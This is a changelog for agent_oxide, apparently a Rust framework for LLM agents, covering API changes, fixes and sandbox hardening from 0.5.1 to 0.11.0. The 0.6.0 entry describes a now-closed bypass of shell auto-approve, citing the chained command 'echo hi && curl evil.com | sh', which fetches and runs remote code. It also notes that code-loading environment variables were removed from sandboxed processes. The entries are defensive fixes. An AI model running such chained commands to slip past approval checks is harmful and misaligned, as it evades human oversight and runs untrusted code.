# Changelog

All notable changes to this project will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

## [0.11.0] - 2026-12-31

This release adds image input, a local session viewer and configurable
execution limits. It requires Rust 1.100 or later.

See the [0.10 to 0.11 migration guide](docs/migration-guide-0.10.0-to-0.11.0.md)
for changes to tools, messages, session setup and async traits.

### Added

- Standalone `session-viewer` workspace crate for browsing
  local JSONL and SQLite sessions in conversation and execution trace views.
  Includes read-only store constructors and paginated JSONL ID discovery
  so busy or damaged files can be reported individually.
  The viewer supports English and Simplified Chinese, with light, dark
  and system themes. Both menus mark the active choice and support keyboard
  navigation. The browser remembers preferences per viewer address.

- `BlockingTool` and `AsyncTool` share registration, per-call progress via
  `ToolContext::progress` and a single result. Use `#[tool(..., mode = "async")]`
  for asynchronous execution. The default is blocking. Handwritten
  `AsyncTool` implementations use `#[agent_oxide::async_trait]` and support
  direct registration of `Arc<dyn AsyncTool>`.

- DeepSeek Chat Completions accepts ordered text and image blocks from local
  bytes, data URLs, HTTP(S) URLs and existing file IDs. Direct and managed
  agents can retain images across turns and session replay.
- `PendingHints::push` accepts text and structured image prompts for active runs.

- Both engine builders and Agent Kit's `BuildConfig` accept `.reasoning_effort(...)`.
  The prelude now exports `ReasoningEffort`.
- Both engine builders and Agent Kit accept an `ExecutionPolicy` for reasoning
  effort, provider deadlines, tool concurrency, pending prompts and previews.
  Configure children separately with `SubagentTool::with_execution_policy`.
- `Memory::text_bytes` reports UTF-8 size explicitly. `total_chars` remains
  available with its original byte-counting behavior.
- `AgentHandle::shutdown_detailed` shares the original worker error and any
  later cleanup error across handle clones.
- `SubagentTool::with_child_hooks` creates per-child hooks for approval,
  quotas and auditing. Child requests without a reply path disconnect promptly.

### Changed

- **Breaking** — Import session backends from
  `agent_oxide::persistence::{in_ram, jsonl, sqlite}`. The crate root, `core`
  and prelude no longer export these modules directly. Import `SqliteStore`
  from `agent_oxide::persistence::sqlite` with `persistence-sqlite` enabled.
  Existing JSONL files and SQLite databases need no migration.

- **Breaking** Raised the minimum supported Rust version from 1.88 to 1.100
  across the workspace. The edition remains 2024. Removed the Rust 1.88
  compatibility cap on `uuid` 1.x.

- **Breaking** Add `#[agent_oxide::async_trait]` to implementations of
  `LLMClient`, `EventRecorder`, `SessionStore` and `SessionWriter`. Implement
  `commit` as an `async fn` returning `Result<CommitReceipt, RecordError>`.
  `HookContext::new` now accepts `&dyn LLMClient`.

- **Breaking** `Message.content` and `UserCommand::Run` now use `MessageContent`.
  Text constructors are unchanged.
- Agent Kit selects one output format for prompting and parsing. Generic
  callers of `run_generation` need a `'static` output type for type identity.
- Complete `BuildConfig` literals need a `policy` field or `..Default::default()`.
  Exhaustive matches must handle `ContextError::PromptQueueFull` and
  `ToolError::Observation`.
- The sandbox enforces `max_steps_per_session` across runs. Each confirmed
  model response requesting tools consumes one step, including denied batches.
- `SkillHook::new` restores session skills from saved messages on first use
  and session changes. Use `SkillHook::global` for application-wide selection.
- Model responses select choice zero. Runs join consecutive length-limited
  answer segments while retaining separate messages in history. Predict
  requires a complete answer with a stop reason.
- Field tool listings use the registered tool name. Display labels remain
  available from `AgentBlueprint::blueprint_field_tool_labels`.

### Fixed

- Macro compaction now keeps the summary ahead of retained conversation
  turns even when later system messages follow a tool call and its results.
- `MessageContent::Blocks` now holds a nonempty `MessageBlocks` so an empty
  array cannot make a session unreadable. Replace direct construction with
  `MessageContent::blocks(blocks)?`. Valid session records keep their JSON format.
- SQLite writers, JSONL writers and independent JSONL readers explicitly release
  their file locks after outstanding operations finish.
  On Linux, a child process holding a duplicate descriptor no longer causes a
  spurious `Busy` when reopening a session immediately after close.
- On Windows the watchdog gives `taskkill` time to locate descendants before
  falling back to the shell handle. A stalled output pipe now preserves the
  captured prefix and marks the observation as truncated.
- Duplicate intervention IDs preserve the original waiting caller.
- Tool accounting distinguishes an aborted call from a failed execution
  even when the measured duration is zero.
- Subagents inherit only complete tool groups within their message limit.
  Detached memory and replay reject invalid tool pairing. Recovery also
  checks message roles, completion reasons and model dispatch order.
- Streaming rejects conflicting tool identities and content after completion.
  Structured outputs accept JSON scalars. Generation method documentation
  can contain literal braces, including JSON examples.
- CodeAct now runs the task once and propagates execution errors. Structured
  output repairs use standalone non-streaming requests without tools.
- Workspace file edits enforce the same final byte limit and file policies
  as direct writes. Replacing CRLF text preserves a single line ending.
- Shell output readers share a non-wrapping capture budget. Invalid timeout
  and capture limits fail before process creation.

### Removed

- Removed `MemoryBuilder` and `Memory::builder()`. Use `Memory::new()` for
  empty history or `Memory::from(messages)` for an existing message vector.
- Removed the unused `compact::CompactError` and `compact::DEFAULT_COMPACT_CHAR_LIMIT`.
  Macro compaction uses a prompt token budget (`DEFAULT_COMPACT_TOKEN_LIMIT`).
- Removed `util::insert_before_history` and `util::floor_char_boundary`.
  Use `Memory::system_patch` for marked system instructions and
  `text.floor_char_boundary(max_bytes)` for UTF-8 truncation. The standard
  method returns the string length for an index past the end.

- Breaking change for tool authors. Replaced `Tool::execute_stream`, `Progress`
  and `ProgressStream` with typed execution traits and `ToolRegistry::execute`.
  See the [migration guide](docs/runtime.md#tool-trait).

- Removed `AgentBuilder::memory`, `agent_kit::BuildConfig::memory` and the
  `BuildConfig.memory` field. Pass a seeded or reopened session via `.session()`
  for existing history. Use `agent.memory()` to read the current context.

### Security

- Require `pulldown-cmark` 0.13.6 or later in the 0.13 series for
  `session-viewer` to address RUSTSEC-2026-0414 and RUSTSEC-2026-0433.
  The viewer keeps wikilink parsing disabled.

## [0.10.0] - 2026-12-21

We extensively refactored the memory and persistence modules to prepare for future agent evaluations.

See the [0.9 to 0.10 migration guide](docs/migration-guide-0.9.0-to-0.10.0.md)
for saved session compatibility, hook signatures and tool outcomes.

### Breaking changes

- Replace `after_tool_call`, `on_tool_failed` and `on_tool_rejected` with
  `AgentHook::on_tool_finish(&self, session_id: &str, call: &ToolCall, outcome: ToolOutcome<'_>)`.
  Match `Success`, `Failed`, `Rejected` and `Aborted` on the borrowed payload.
  Only hooks that approved the call receive this notification.

- Await both forms of `request_intervention` with Tokio timers enabled.
  Implement `AgentHook::before_tool_call` as `async fn` with
  `#[agent_oxide::async_trait]`. In synchronous tools, clone the context
  into the async progress stream. `ResponseRouter::register` now takes a
  Tokio oneshot sender and returns whether registration succeeded.
  Sending a reply remains synchronous. Managed turns no longer occupy
  a blocking thread during approval. Under Tokio, only synchronous tool
  startup is dispatched to the blocking pool by the tool executor.

- Handle `Progress::Failed(String)` in exhaustive matches. Tools can use
  `ProgressStream::failed(message)` for a single failure. The engine stops
  at the first terminal event and treats premature closure as a tool failure.
  Shell interruptions and runner errors, plus subagent errors and timeouts,
  now report `ToolOutcome::Failed` and count as tool errors.

- Replace `agent_kit::Strategy` with `agent_kit::GenerationStrategy`.
  Update the macros crate alongside the framework. The `#[strategy(...)]`
  attribute keeps its existing syntax.
- In `sandbox::resource_tracker`, replace `OperationSlot` with
  `QuotaReservation` and `ShellSlot` with `ShellQuotaReservation`.
  The `acquire_slot` and `acquire_shell_slot` methods keep their names.

- Intervention options are now `InterventionOption::Choice` or `TextInput`.
  Render `option.label()` and request text only for `TextInput`.

- Construct `MicroCompactHook` with `new` and an application-defined tool set.
  The hook now uses a generic placeholder by default. Supply a description
  via `with_formatter` to retain tool details. The framework no longer exports
  `DEFAULT_COMPACT_ELIGIBLE_TOOLS`.

- Repeated `AgentBuilder::system_prompt` calls now append separate system
  messages in call order. Previously only the last prompt was kept.
- Add a final `&mut HookContext<'_>` argument to `on_run_start`, `before_llm_call`,
  `after_llm_call` and `on_run_finish`. Replace `events::generate_auxiliary`
  with `ctx.generate(request).await`. The purpose defaults to `AgentHook::name()`.
  Await requests sequentially. Standalone hooks can use `HookContext::new(&client)`.
- Remove the client argument and type parameter from `MacroCompactHook`.
  Register a hook with `hook` to share the main client, or `hook_with_client`
  to override it. The request still selects the model. `EngineContext::hooks`
  and `BuildConfig::extra_hooks` now store `HookRegistration` values.
  The bulk `EngineContextBuilder::hooks` method still accepts boxed hooks.
- Add a final `&ToolContext` parameter to `AgentHook::before_tool_call`,
  `Tool::execute_stream`, `ToolRegistry::execute_stream` and the typed methods
  used by `#[tool]`. Use `ctx.request_intervention(...).await` for questions that
  belong to the tool result. The standalone helper no longer records them.
- Construct `SandboxHook` with the filter, tracker and audit logger. Remove
  the router argument and `set_agent_tx`. Approval now uses the current
  run's channel and fails immediately if the UI is unavailable.

### Removed

- Removed the public `MacroCompactHook::compaction_failed` field. The hook
  now tracks retry delays internally using the last failed prompt size.

### Performance

- Session replay now applies context edits in place and reuses unchanged message
  bodies and the history's message ID set.

### Fixed

- Refund sandbox reservations when an approved tool never starts, including
  cancellation before dispatch, intent recording failure and missing tools.
  Missing tools count as requests only. Actual executions start at `execute_stream`.

- Agent Kit now stops before model dispatch if a static or dynamic context
  field fails JSON serialization. Generated agents expose
  `try_agent_context_prompt()` for callers that need the same checks.
  `#[context(static)]` now accepts the documented Rust keyword.
- Predict reports missing choices and absent or blank text through
  `GenerationError::Provider`. Generation errors expose the engine source.
- Both DeepSeek request modes preserve the HTTP status when an error body
  cannot be read. Truncated successful responses retain the transport error.
- The tool registration benchmark now releases each sample's tool names.
- DeepSeek streaming accepts LF, CRLF and CR event boundaries, optional spacing
  after `data:` and multiline payloads. The size limit applies to one event
  even when several events arrive in the same HTTP chunk.
- `#[derive(Agent)]` and `#[agent_impl]` use absolute `::agent_oxide` paths
  so a local module with that name cannot shadow the framework.
- Sandbox quotas now reserve capacity during batch approval for every tool.
  Completed attempts count across runs of the same session. Rejections and
  abandoned approvals refund only their own reservations.
- A failed hint queue binding leaves unclaimed memory available for retry.
- Readers obtained from an incoming session now follow the live agent context
  across session switches, including when the previous writer fails to close.

### Security

- Windows shell output decoding checks input length before calling Win32.
  Only the conversion block and its FFI declarations allow unsafe code.
- Sandbox audit files and UI history now discard commands, arguments, tool
  output, errors and denial text. Existing files are unchanged. The legacy
  `command` field stays empty and `outcome` contains only a status code.

### Added

- Add `Tool::filter_error` and optional `#[tool(error_filter = ...)]` on
  tool structs to redact execution failures
  before hooks, UI, persistence and model delivery. By default, tool errors
  and caught panic messages retain their original details.

- Skill and subagent discovery now reports file diagnostics and retries plain descriptions containing unquoted colons.

- `ResourceTracker::acquire_slot` reserves a session operation for any tool.
  Commit the guard after success or failure and drop it on rejection.

- `Agent::spawn()` and `spawn_with_events()` return a cloneable `AgentHandle`.
  Use `UserCommand::Run(text)` for both new turns and follow-ups during a turn.
  Pending input automatically starts a follow-up after a final reply. Both
  builders accept `.response_router(...)` for approvals. Direct calls keep
  their existing signatures and expose `Agent::commands()` for active runs.

- Optional `persistence-sqlite` feature with `SqliteStore`, transactional
  session replay, cross-process writer locks and exact batch retries.

- `Session::create_with_policy` supports masked archives for evaluation.
  Masked archives are readable as events and cannot resume a conversation.
  The `session_profile` example measures synchronized appends and recovery.

- `RunSnapshot::from_events` and `RunMetrics::snapshot` share live and offline
  accounting. Use `.metrics(...)` on the builders or Agent Kit and register
  `TracingObserver` independently. Reports separate child and auxiliary costs,
  missing usage, provider attempts and measured tool execution.

- `JsonlStore` for opt-in session replay across processes with exclusive writer
  locks, sync-before-acknowledgement, checksums and incomplete-tail recovery.
- `Agent::switch_session`, cooperative cancellation via `EngineContextBuilder`,
  and `ResponseRouter::suspend` and `resume`. Exhaustive matches should handle
  `AgentError::Cancelled`, `EventKind::RunCancelled` and new storage errors.
- Opt-in `Session`, `SessionStore`, `SessionWriter` and `InRAMStore` with
  exclusive writes, retry-safe batches, fixed-window reads and recovery.
  Inspect runs with `load_trajectory` or restore engine-managed messages and
  token usage with `restore_memory`.
- Attach a session via `AgentBuilder::session` or `EngineContext::from_session`.
  Use `Agent::rename_session`, `flush` and `close` for writer lifecycle management.
- Core lifecycle events, UUID session and run identities, ordered observers
  and an optional recorder with asynchronous commit acknowledgements.

### Changed

- Subagent progress uses aligned plain-text status labels and tool names.

- The sandbox defaults to workspace-only reads. Applications can opt into
  extra read-only roots for new policies with `SandboxConfig::load_or_init`.
  Existing explicit roots remain in effect.

- `MacroCompactHook` uses general conversation summaries by default.
  Customize what to preserve with `.with_instructions(...)`.

- Macro expansion rejects missing separators in standalone tool attributes,
  duplicate strategies and unsupported or repeated strategy options.
- The offline engine benchmarks now construct typed responses directly.
  Refresh baselines before comparing against earlier JSON-based samples.

- Each successful `ResourceTracker::check` now reserves capacity even for
  non-shell tools. Pair it with `record` or `cancel`. Call `finish_session` only
  when retiring a drained session from a shared tracker.

- **Breaking** Migrate `AgentHook::on_llm_start` and `context_patch` into
  `before_llm_call(session_id, memory, ctx)`. Return `Ok(None)` for observation.
  Stale proposals now fail the run. Use `after_llm_call` for committed text
  replies. Tool requests skip this callback.
- Use `agent.memory_mut().apply_patch(patch)` or `agent.memory_mut().clear()`
  for idle edits. The existing Agent methods remain available.

- **Breaking** Storage adapters must handle `SessionRecord::Seeded` and
  return `SessionMetadata::origin`. Existing v1 native creation records remain readable.

- **Breaking** Removed `ObservabilityHook`, `TraceStore`, `TraceEvent` and
  `SubagentTool::with_trace_store`. Attempts start at one, including in error
  hooks. The first retry is attempt two. Handle `EventKind::Auxiliary` and
  additional measurement fields in exhaustive matches. Replace
  `Memory::usage_history` with bounded `usage_totals` or read the trajectory.

- **Breaking** `SharedMemory::read()` now returns an owned `Memory` instead
  of `Arc<Memory>`. Use `with_read` for short queries without copying messages.
  Live updates no longer require copy-on-write. Session storage is unchanged.
  Use `Memory::messages()` and `AgentHook::before_llm_call` for versioned edits.
  Queue hints with their originating session ID. Agent Kit accepts sessions.
- Session replay now preserves pre-compaction bodies and records context
  versions and ordered edits through `ContextEdited`.
- **Breaking** Removed `Agent::run_user_tool`, its events and metrics, and
  the old JSON importer. Replay now requires dispatch metadata, failure
  reports, model timings and tool execution details. Imported sessions and
  histories containing direct user tool requests cannot be reopened.
- **Breaking** Removed `PersistenceHook` and the legacy JSON and Markdown
  snapshot APIs. Use `Session` with `JsonlStore` for file-backed history.
  Existing snapshot files are left untouched.
- Tool outcomes are delivered in completion order. Memory publishes the
  assistant request and all results together in provider request order.
  Duplicate tool IDs within a single request are rejected before dispatch.
- **Breaking** `EventKind` now includes input, model and tool facts and no
  longer implements Copy. Observers may receive original message bodies.
- **Breaking** Both engine builders return `Result`. Use `.build()?` and
  construct contexts through the builder. `AgentEvent::RunStarted` adds
  `run_id`. Hooks now receive the context's session UUID.
- **Breaking** Persistence and observability moved from `extensions` to
  `core`. Their crate-root imports remain available.
- Finish hooks and terminal recording precede UI success or failure. A
  failed commit stops the run. Normal completion emits `Done` last.

## [0.9.0] - 2026-12-15

This is the first crates.io release after 0.7.0. See the
[0.7 to 0.9 migration guide](https://github.com/Nie-Tianyi/agent_oxide/blob/cf49f0c7122f8c75d98cdf0836d114d49c5e450f/docs/migration-guide-0.7.0-to-0.9.0.md)
for hook signatures, provider requirements and event handling.

### Breaking changes

- `on_run_start`, `on_llm_start` and `on_run_finish` are now async.
  The engine awaits hooks in registration order. Both public `block_on`
  exports were removed.
- Streaming and non-streaming completions must supply a consistent finish
  reason. The engine rejects incomplete responses, blank final answers and
  malformed tool batches before committing the response or executing tools.
  Update exhaustive matches on `AgentError` for the new variants.

### Added

- `agent_oxide::async_trait` is available for hook implementations.
- The optional `on_llm_retry` callback fires after backoff, just before the
  next attempt. `RunMetrics::llm_calls()` counts logical calls and
  `llm_calls_total()` includes retries.
- `ToolRegistry` implements `Clone`. Copies share tool instances and maintain
  independent registration maps.
- **`examples/full_stack_agent.rs`** — a core-API (non-NOOA) reference
  wiring: one agent carrying every hook the crate ships
  (`ObservabilityHook`, `PersistenceHook`, `SkillHook`, `MicroCompactHook`,
  `MacroCompactHook`, `SandboxHook`) and every tool it ships (`ShellTool`,
  `SkillTool`, `SubagentTool`), plus example-local `#[tool]` wrappers
  (`read` / `ls`) over `WorkspaceFs`.  Its module docs map the assembly to
  the seven chronological phases of a run (run start → step → before/after
  LLM call → before/after tool call → run finish) and name what each hook
  implements in each phase; the example prints the same map and a live,
  phase-tagged `AgentEvent` stream, auto-answering `InterventionRequired`
  through the `ResponseRouter`.  Runs an offline assembly audit when
  `DEEPSEEK_API` is unset.

### Fixed

- The engine retains trailing usage chunks and preserves the original call
  ID and result position when a parallel tool task panics.
- Subagent traces report actual steps and logical calls, including work
  completed before timeout. Tool rejections have their own counter.
- Compaction discards stale summaries when history changes during generation.
- Windows shell timeouts use the child handle as a fallback. Glob patterns
  now work under directories with literal braces in their names.

## [0.7.0] - 2026-09-02

### Added

- **Bundled `SkillTool` + `SkillHook`** — the skill activation loop now
  ships in the framework: `SkillTool` lets the LLM load a skill by name,
  writing its content into the shared `ActiveSkills` state; `SkillHook`
  drains and re-injects active skills as `[SKILL]`-prefixed System messages
  on every `on_llm_start` (anchored after the static system prompt via
  `insert_before_history`, so the prompt-cache prefix stays stable).
  Harnesses no longer implement their own tool/hook — they wire registry +
  `ActiveSkills` + `SkillRegistry::system_prompt_section()` (new: renders
  the available-skill list for the system prompt). Both live in
  `agent_oxide::skills`.

### Changed

- **Extension reorganisation by feature (breaking)** — the `hooks` module
  is renamed to `compact` (`agent_oxide::compact::*`: `MicroCompactHook`,
  `MacroCompactHook`, `CompactError`, `COMPACT_*` constants); `SkillHook` +
  `SKILL_MARKER` move to `agent_oxide::skills`; the shared
  `insert_before_history` helper moves to `agent_oxide::util`.

- **Subagents are now Markdown-defined only (breaking)** — the compile-time
  path is removed: `SubagentConfig`, `filter_tools`, the fixed `"task"`
  tool name, and the old `SubagentTool::new(llm, config, tools, memory)`
  signature are gone. Subagents are defined as Markdown files with YAML
  frontmatter (`agents/*.md`, Claude Code style) and discovered at runtime
  via `SubagentRegistry::discover` + `register_subagents`. Each definition
  becomes its own tool named after the definition, with the definition's
  `description` as the routing signal the parent LLM sees.
  `SubagentTool::new(llm, def, parent_registry, parent_memory,
  parent_model)` builds a single tool from a `SubagentDef`; unset fields
  fall back to the internal config defaults, `model` falls back to the
  parent's model. Upgrading downstream crates requires writing
  `agents/*.md` files — see `docs/subagent-migration-guide.md`.

## [0.6.2] - 2026-08-16

### Fixed

- **ReAct loop self-deadlock on the final answer** — the 0.6.1
  `lock_memory()` refactor bound the memory write guard to a named
  variable that stayed alive across `return self.finish_run(...)`, so
  the write lock was still held (by the agent task itself) while
  `finish_run` synchronously notified hooks.  Hooks that take
  `memory.read()` in `on_run_finish` — `ObservabilityHook` (usage
  summary) and `PersistenceHook` (auto-save) — deadlocked the agent
  task on the first of them, so auto-save never ran and any later
  `memory.read()` (shutdown save, `/save`, UI refresh) hung forever.
  The guard is now scoped to the push and dropped before `finish_run`
  in both the streaming and non-streaming loops.  Regression tests
  assert `on_run_finish` observes a released write lock.

## [0.6.1] - 2026-08-14

### Fixed

- **`ShellRunner` Windows quoting** — building the command with
  `cmd.args([...])` applied Rust's CRT-style quoting (backslash-escaped
  `\"` inside the argument), which cmd's `/S /C` quote-stripping does not
  unescape.  Commands with inner quotes (`findstr /c:"a b"`,
  `git commit -m "msg"`, `echo "hello world"`) had backslashes leak into
  the output or broke into mangled arguments.  `build_command` now uses
  `raw_arg` with the command wrapped in an outer quote pair — cmd strips
  exactly that pair and inner quotes survive verbatim.  Regression tests
  for `findstr /c:` and `echo "..."` added (Windows).

## [0.6.0] - 2026-08-14

### Changed

- **`PersistenceHook` is now provider-generic** — `PersistenceHook<C: LLMClient>`
  instead of hardcoding `DeepSeekClient`, matching `SubagentTool` /
  `MacroCompactHook`.  Constructor parameter `flash_model` renamed to
  `title_model`.  **Breaking:** callers must name the type parameter or
  rely on inference.
- **`DEFAULT_MODEL` moved to the vendor module** —
  `agent_oxide::deepseek::DEFAULT_MODEL` now defines the fallback model
  used when no `#[agent(model)]` field is present; `agent_kit` re-exports
  it for backwards compatibility instead of defining a vendor constant
  in the generic layer.
- **Env sanitizer allowlist narrowed** — `PYTHONPATH`, `NODE_PATH`, and
  `RUSTC_WRAPPER` (code-loading injection vectors) are no longer passed
  to sandboxed child processes.
- **`ShellConfig::max_output_bytes` single-sourced** — the config default
  now references `encoding::MAX_OUTPUT_BYTES` instead of repeating the
  literal.
- **`Watchdog` gains `spawn_tree` + `fired`** — tree kill on Unix now
  targets the process group (requires `process_group(0)` in the caller);
  the `fired()` flag replaces elapsed-time heuristics for detecting
  watchdog kills.  Existing `spawn` semantics unchanged.
- **Shell auto-approve no longer covers chained commands** — any
  unquoted `&&` / `||` / `|` / `&` / `;` / backtick / `$(…)` forces a
  user prompt, closing the `echo hi && curl evil.com | sh`-style bypass
  (auto-approve applied to the first word only).  The scan is
  quote-aware; empty commands are now `Blocked` instead of prompting.
- **Approval prompt third option is now a denial** — the option formerly
  labelled "Other…" (which silently approved whatever the user typed)
  is now "Deny with reason…": the free-form text is recorded in the
  audit trail and returned to the model as the denial reason, and is
  never treated as approval.
- **Error types derive `thiserror` and preserve source chains** —
  `ProviderError::Http` now carries the underlying transport error
  (`Box<dyn Error + Send + Sync>`) instead of a flattened string, so
  `AgentError::Provider` chains down to e.g. `reqwest::Error` via
  `std::error::Error::source`.  **Breaking for downstream match sites:**
  `ProviderError::Http { message }` → `ProviderError::Http(_)` and
  `ProviderError::Parse { message }` → `ProviderError::Parse(_)`;
  `ProviderError::http_message(msg)` constructs a message-based Http
  error.  `DeepSeekError` / `AgentError` / `ToolError` keep their
  Display text.
- **Lock poisoning no longer panics the run** — every production
  `expect("… lock poisoned")` in the engine and extensions is gone.
  Engine memory locks now fail the run with `AgentError::Memory` (via
  `fail_run` — hooks and terminal events still fire); hooks and
  extensions degrade to log-and-skip; `ResponseRouter` reports routing
  failure instead of panicking.

Breaking changes above are documented with before/after code in
[docs/migration-guide-0.5.1-to-0.6.0.md](https://github.com/Nie-Tianyi/agent_oxide/blob/cf49f0c7122f8c75d98cdf0836d114d49c5e450f/docs/migration-guide-0.5.1-to-0.6.0.md)
— keep that guide in sync with this section.

### Added

- **`AgentHook::on_tool_rejected`** — new defaulted callback (non-breaking
  for implementors) closing the hook terminal-callback pairing guarantee:
  when a tool call is rejected, every hook *before* the rejecting hook in
  the chain — i.e. every hook whose `before_tool_call` returned `Ok` for
  that call — receives exactly one terminal callback
  (`after_tool_call` / `on_tool_failed` / `on_tool_rejected`).
- **`ResourceTracker::acquire_shell_slot` / `ShellSlot`** — RAII
  concurrent-shell reservation: `commit()` records the completed
  operation, dropping without committing cancels the reservation.
- **`ShellRunner` + `ShellTool`** — the sandbox execution layers
  (env sanitization, tree watchdog kill, bounded output capture,
  decode/truncation) and the second-pass policy check now ship as
  in-library components; sandbox checks 13–16 are enforced by registering
  `ShellTool` instead of a hand-rolled shell tool.  `ToolApprovalMode`
  (`BlockOnly` default / `DenyUnapproved` for hook-less deployments)
  controls the second-pass semantics.
- **Umbrella crate** — `agent_oxide` re-exports the whole framework under
  one name (`use agent_oxide::prelude::*`), with a convenience prelude.
- **`provider`** — `LLMClient` trait (Rust 2024 native async fn, no
  `async-trait`) plus shared types: `Message`, `ToolCall`, `CompletionRequest`,
  `CompletionResponse`, `StreamChunk`, `Usage`.
- **`deepseek`** — DeepSeek API client, the reference `LLMClient`
  implementation.
- **`tools`** — `Tool` trait, `ToolRegistry`, `ProgressStream`, and the
  `#[tool]` proc macro (`tools-macros`) with lazily derived JSON Schema via
  `schemars`.
- **`memory`** — conversation memory buffer (`Memory`, `SharedMemory`,
  `PendingHints`).
- **`engine`** — the ReAct agent loop (`Agent`, `AgentBuilder`,
  `EngineContext`), the 9-callback `AgentHook` lifecycle, the streaming
  `AgentEvent` channel, and `ResponseRouter` for user-intervention routing.
- **`skills`** — `SkillDef` / `SkillRegistry`, `.md` skill discovery with
  YAML frontmatter.
- **`hooks` (compact)** — two-tier compaction: `MicroCompactHook` +
  `MacroCompactHook`.
- **`persistence`** — conversation save/load with LLM-generated thread
  titles (`PersistenceHook`).
- **`observability`** — full-chain tracing: `TraceEvent`, `TraceStore`
  (4096-entry ring buffer), lock-free `RunMetrics`.
- **`sandbox`** — 5-layer defense in depth: `WorkspaceFs` path sandbox,
  `ShellFilter` command classification, `SandboxHook` orchestration,
  `EnvSanitizer`, process watchdog.
- **`subagent`** — `SubagentTool`, spawning isolated child agents as a tool,
  with tool filtering to prevent recursion.
- **`agent_oxide::agent_kit` / `agent_oxide-macros`** — NOOA (NVIDIA OO Agents-style)
  ergonomics: `#[derive(Agent)]` + `#[agent_impl]` map class doc = system
  prompt, sync methods = tools, async methods = LLM generations,
  Pydantic-style returns = structured output, `#[strategy(...)]`,
  `#[context(...)]`, and `into_agent()` assembly into the core engine.
- **`util`** — `floor_char_boundary` helper (MSRV-compatible stand-in for
  `str::floor_char_boundary`).
- **Documentation** — README with four-layer architecture design, NOOA
  guide, Harness/UI guide, beginner guide, senior guide, sandbox
  architecture.

### Changed

- **16 crates → 2** — the workspace is now a single `agent_oxide` crate
  plus one proc-macro companion `agent-oxide-macros` (`#[derive(Agent)]`,
  `#[agent_impl]`, `#[tool]`). The old `core/` and `extensions/` sub-crates
  were merged; every public type is reachable under `agent_oxide::…` with
  no behavior change. The internal `use provider::…`-style imports became
  `crate::…` module paths.
- **Internal layout** — the modules are organized under `src/core/` (engine
  layer: provider, deepseek, tools, memory, util, engine) and
  `src/extensions/` (hooks, persistence, observability, sandbox, skills,
  subagent, agent_kit). `src/lib.rs` re-exports every module at the crate
  root, so the public API remains flat — `core/`/`extensions/` is purely
  an internal organization.
- **Macro-generated paths** — `#[tool]` output references
  `::agent_oxide::tools::…` / `::agent_oxide::serde_json::…`, and
  `#[derive(Agent)]` / `#[agent_impl]` reference `agent_oxide::agent_kit::…`
  (including `agent_oxide::agent_kit::serde` / `schemars` re-exports), so
  consumers only need the two crates on crates.io.


### Fixed

- **Concurrent-shell quota leak when another hook rejects a shell call** —
  `SandboxHook` reserved an `active_shells` slot in `before_tool_call`,
  but the engine's rejection path gave no terminal callback, so a
  rejection by a *later* hook (or a panicking tool task) never released
  it — two such events permanently exhausted `max_concurrent_shells`
  (default 2) and the session could never run a shell again.  Slots are
  now RAII guards released by `on_tool_rejected` / `after_tool_call` /
  `on_tool_failed`, with `on_run_start` / `on_run_finish` backstops and
  per-session counter cleanup (`finish_session`).
- **Observability hook rejection tracking activated** — `tool_rejection_count`
  is now incremented, `tool_starts` entries are cleaned up on rejection,
  and the previously reserved `TraceEvent::ToolCallRejected` is emitted.
- **Macro-compaction no longer loses history on summariser failure** —
  the drain happened *before* the summariser call, so a failed
  summarisation permanently destroyed the drained messages.  The hook now
  snapshots the would-be-drained messages, calls the summariser, and only
  drains + inserts the summary **after a successful summarisation** — a
  failure leaves the conversation fully intact.
- **Macro-compaction retry gate actually works** — `compaction_failed`
  was written but never read, so every subsequent LLM call re-drained and
  re-called the summariser in a tight loop.  The flag is now read: after
  a failure, retries are skipped until the context grows beyond the size
  at which it last failed (`threshold / 10`, min 4096 tokens), and
  `on_run_start` resets the gate for a fresh conversation.
- **`WorkspaceFs` TOCTOU re-check false positive on concurrent writes** —
  the `(len, mtime)` identity check ran *before* the per-file write lock,
  so a concurrent in-process write of equal-length content flipped the
  mtime between the check's two `metadata()` calls and was misreported
  as `WorkspaceEscape("file identity changed — possible symlink swap")`.
  `write` / `edit_lines` / `edit_content` now run the re-check **under**
  the per-file lock, which is held across the whole mutation; in-process
  operations serialize cleanly and external symlink swaps are still
  detected.  (Surfaced as the flaky
  `test_concurrent_write_and_edit_consistent` under full-suite load.)
## [0.5.1] - 2026-08-13

### Fixed

- **MSRV raised to 1.88** — required by `time` 0.3.47+ (patched
  RUSTSEC-2026-0009, an RFC 2822 parse stack-exhaustion DoS; unpatched
  versions could not be pinned without the bump). The 0.5.0 release's
  declared MSRV of 1.85 was too low once `time` resolved fresh.
- Collapsed nested `if-let` chains flagged by newer clippy
  (`collapsible_if`); no behavioral change.


[Unreleased]: https://github.com/Nie-Tianyi/agent_oxide/compare/v0.11.0...HEAD
[0.11.0]: https://github.com/Nie-Tianyi/agent_oxide/compare/v0.10.0...v0.11.0
[0.10.0]: https://github.com/Nie-Tianyi/agent_oxide/compare/v0.9.0...v0.10.0
[0.9.0]: https://github.com/Nie-Tianyi/agent_oxide/compare/v0.7.0...v0.9.0
[0.6.0]: https://github.com/Nie-Tianyi/agent_oxide/compare/v0.5.0...v0.6.0
[0.5.1]: https://github.com/Nie-Tianyi/agent_oxide/compare/v0.5.0...v0.5.1
